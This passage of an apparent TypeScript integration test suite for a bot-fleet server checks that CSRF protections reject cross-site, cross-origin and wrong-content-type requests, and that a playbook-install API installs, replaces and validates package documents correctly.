      await expect.poll(async () =>
        (await transcript(bot.threadId)).some((m) => typeof m.tool?.name === "string" && m.tool.name.startsWith("Fell over to")), { timeout: 30_000 }).toBe(true);
      await expect.poll(async () =>
        (await api("GET", "/api/bots?messages=0")).body.bots.find((b: { id: string }) => b.id === bot.id)?.busy, { timeout: 30_000 }).toBe(false);

      const completed = await transcript(bot.threadId);
      expect(completed.find((m) => m.tool?.name.startsWith("Fell over to"))?.tool?.ok).toBe(true);
      const sent = completed.find((m) => m.role === "user")!;
      expect(sent.contextInjections?.filter((c) => c.source === "skill")).toHaveLength(1);
      // and the Trajectory's history lists the step once as well
      const history = await api("GET", `/api/threads/${bot.threadId}/events?view=trajectory&limit=500`);
      const injected = history.body.entries.filter(
        (entry: any) => entry.data?.type === "context.injected" && entry.data.source === "skill",
      );
      expect(injected).toHaveLength(1);
    } finally {
      await api("DELETE", `/api/bots/${bot.id}`);
      await api("PATCH", "/api/instances/toolIo", { enabled: false });
    }
  }, 90_000);
});

describe("CSRF security hardening", () => {
  /** Makes a raw HTTP request with full header control, returns { status, body } */
  const rawRequest = (options: {
    method?: string;
    path?: string;
    headers?: Record<string, string>;
    body?: string;
  }): Promise<{ status: number; body: string }> => new Promise((resolve, reject) => {
    const req = request({
      hostname: "127.0.0.1",
      port: PORT,
      path: options.path ?? "/api/bots",
      method: options.method ?? "POST",
      headers: options.headers ?? {},
    }, (res) => {
      let data = "";
      res.on("data", (chunk) => data += chunk);
      res.on("end", () => resolve({ status: res.statusCode ?? 0, body: data }));
    });
    req.on("error", reject);
    if (options.body) req.write(options.body);
    req.end();
  });

  it("rejects cross-site sec-fetch-site POST with 403 even with no Origin header", async () => {
    const result = await rawRequest({
      method: "POST",
      path: "/api/bots",
      headers: {
        "sec-fetch-site": "cross-site",
        "content-type": "application/json",
        "content-length": "2",
        // no origin header
      },
      body: "{}",
    });
    expect(result.status).toBe(403);
    expect(result.body).toContain("forbidden: cross-site request");
  });

  it("rejects mutating API request with text/plain body and 415", async () => {
    const result = await rawRequest({
      method: "POST",
      path: "/api/bots",
      headers: {
        "content-type": "text/plain",
        "content-length": "5",
      },
      body: "hello",
    });
    expect(result.status).toBe(415);
    expect(result.body).toContain("unsupported media type");
  });

  it("accepts mutating API request with application/json body", async () => {
    const result = await rawRequest({
      method: "POST",
      path: "/api/bots",
      headers: {
        "origin": `http://127.0.0.1:${PORT}`,
        "content-type": "application/json",
        "content-length": "2",
      },
      body: "{}",
    });
    expect(result.status).toBe(201);
  });

  it("accepts mutating API request with application/json; charset=utf-8 body", async () => {
    const result = await rawRequest({
      method: "POST",
      path: "/api/bots",
      headers: {
        "origin": `http://127.0.0.1:${PORT}`,
        "content-type": "application/json; charset=utf-8",
        "content-length": "2",
      },
      body: "{}",
    });
    expect(result.status).toBe(201);
  });

  it("rejects Origin from a different loopback port with 403", async () => {
    const result = await rawRequest({
      method: "POST",
      path: "/api/bots",
      headers: {
        "origin": "http://127.0.0.1:9999",
        "content-type": "application/json",
        "content-length": "2",
      },
      body: "{}",
    });
    expect(result.status).toBe(403);
    expect(result.body).toContain("forbidden: cross-origin request");
  });

  it("refuses mutating API requests that carry Cloudflare tunnel markers", async () => {
    const result = await rawRequest({
      method: "POST",
      path: "/api/bots",
      headers: {
        "content-type": "application/json",
        "content-length": "2",
        "cf-ray": "fixture-ray",
      },
      body: "{}",
    });
    expect(result.status).toBe(403);
    expect(result.body).toContain("named tunnel");
  });

  it("accepts Origin from the server's own port", async () => {
    const result = await rawRequest({
      method: "POST",
      path: "/api/bots",
      headers: {
        "origin": `http://127.0.0.1:${PORT}`,
        "content-type": "application/json",
        "content-length": "2",
      },
      body: "{}",
    });
    expect(result.status).toBe(201);
  });

  it("accepts Origin from candidate desktop UI ports (18799, 28799)", async () => {
    for (const port of [18799, 28799]) {
      const result = await rawRequest({
        method: "POST",
        path: "/api/bots",
        headers: {
          "origin": `http://127.0.0.1:${port}`,
          "content-type": "application/json",
          "content-length": "2",
        },
        body: "{}",
      });
      expect(result.status).toBe(201);
    }
  });

  it("allows bodiless mutating POST (e.g. /api/runtime/quiesce)", async () => {
    const owner = JSON.parse(readFileSync(join(home, ".botfleet", "harness-owner.json"), "utf8"));
    const result = await rawRequest({
      method: "POST",
      path: "/api/runtime/quiesce",
      headers: {
        "authorization": `Bearer ${owner.nonce}`,
        "origin": `http://127.0.0.1:${PORT}`,
        // no content-type, no content-length
      },
      // no body
    });
    // 200 means accepted; 409 means active work (acceptable here); either way not 403/415
    expect([200, 409]).toContain(result.status);
    // clean up if quiesced
    if (result.status === 200) {
      await new Promise<void>((resolve) => {
        const req = request({
          hostname: "127.0.0.1",
          port: PORT,
          path: "/api/runtime/quiesce",
          method: "DELETE",
          headers: { "authorization": `Bearer ${owner.nonce}` },
        }, () => resolve());
        req.end();
      });
    }
  });
});

describe("bot playbooks install API", () => {
  /** A minimal valid `botfleet.package`.  The schema requires more than looks
   *  obvious — license, outcomes, setupMinutes, requirements, and an agent
   *  carrying `appearance` plus the playbook keys it uses — so this mirrors the
   *  fixture the resolver's own tests use rather than approximating one. */
  const packageDocument = (playbooks: unknown[]) => ({
    format: "botfleet.package",
    version: 1,
    package: {
      id: "signal-desk",
      release: "1.0.0",
      name: "Signal Desk",
      tagline: "Find and explain the signal.",
      summary: "A two-bot signal workflow.",
      category: "Research",
      author: { name: "BotFleet" },
      license: "MIT",
      outcomes: ["Produce a concise signal brief."],
      setupMinutes: 4,
      requirements: { apps: [], capabilities: [] },
      agents: [
        {
          key: "scout",
          name: "Package Scout",
          appearance: { color: "cyan" },
          playbooks: playbooks.map((playbook) => (playbook as { key: string }).key),
        },
      ],
      playbooks,
    },
  });

  const PLAYBOOK = {
    key: "signal-check",
    name: "Signal Check",
    summary: "Confirm a source before believing it.",
    triggers: ["release notes", "roadmap"],
    instructions: "Open the primary source and quote it.",
  };

  const playbooksOf = async (botId: string) =>
    (await api("GET", "/api/bots")).body.bots.find((b: { id: string }) => b.id === botId)?.playbooks;

  it("installs a playbook from a package document, which was previously impossible", async () => {
    // `playbooks` is rendered into every prompt but had no way to become
    // non-empty: absent from the profile patch schema, and the only writer was
    // a whole-team import that can only reach bots it just created. All twelve
    // live bots carried an empty list for that reason.
    const bot = (await api("POST", "/api/bots")).body.bot;
    try {
      expect(bot.playbooks ?? []).toEqual([]);
      const done = await api("POST", `/api/bots/${bot.id}/playbooks`, packageDocument([PLAYBOOK]));
      expect(done.status).toBe(201);
      expect(done.body.installed.map((p: { key: string }) => p.key)).toEqual(["signal-check"]);
      expect(await playbooksOf(bot.id)).toHaveLength(1);
    } finally {
      await api("DELETE", `/api/bots/${bot.id}`);
    }
  });

  it("installs a named subset through the wrapped shape", async () => {
    const bot = (await api("POST", "/api/bots")).body.bot;
    try {
      const other = { ...PLAYBOOK, key: "report", name: "Report", summary: "Then write it up." };
      const done = await api("POST", `/api/bots/${bot.id}/playbooks`, {
        document: packageDocument([PLAYBOOK, other]),
        keys: ["report"],
      });
      expect(done.status).toBe(201);
      // Named subset only — `signal-check` was in the package but not asked for.
      expect(done.body.installed.map((p: { key: string }) => p.key)).toEqual(["report"]);
    } finally {
      await api("DELETE", `/api/bots/${bot.id}`);
    }
  });

  it("replaces a re-installed key in place rather than duplicating it", async () => {
    const bot = (await api("POST", "/api/bots")).body.bot;
    try {
      await api("POST", `/api/bots/${bot.id}/playbooks`, packageDocument([PLAYBOOK]));
      const updated = { ...PLAYBOOK, instructions: "Open the primary source, quote it, then date it." };
      const again = await api("POST", `/api/bots/${bot.id}/playbooks`, packageDocument([updated]));
      expect(again.status).toBe(201);
      const stored = await playbooksOf(bot.id);
      expect(stored).toHaveLength(1);
      expect(stored[0].instructions).toBe("Open the primary source, quote it, then date it.");
    } finally {
      await api("DELETE", `/api/bots/${bot.id}`);
    }
  });

  it("refuses a body that is not a package, and a key the package lacks", async () => {
    const bot = (await api("POST", "/api/bots")).body.bot;
    try {
      const notAPackage = await api("POST", `/api/bots/${bot.id}/playbooks`, { nope: true });
      expect(notAPackage.status).toBe(422);
      expect(notAPackage.body.error).toMatch(/package/i);
      // Asked for something by name that does not exist: an error, not a no-op.
      const missingKey = await api("POST", `/api/bots/${bot.id}/playbooks`, {
        document: packageDocument([PLAYBOOK]),
        keys: ["not-declared"],
      });
      expect(missingKey.status).toBe(422);
      expect(missingKey.body.error).toMatch(/not-declared/);
    } finally {
      await api("DELETE", `/api/bots/${bot.id}`);
    }
  });

  it("404s for a bot that does not exist", async () => {
    expect((await api("POST", "/api/bots/does-not-exist/playbooks", packageDocument([PLAYBOOK]))).status).toBe(404);
  });
});
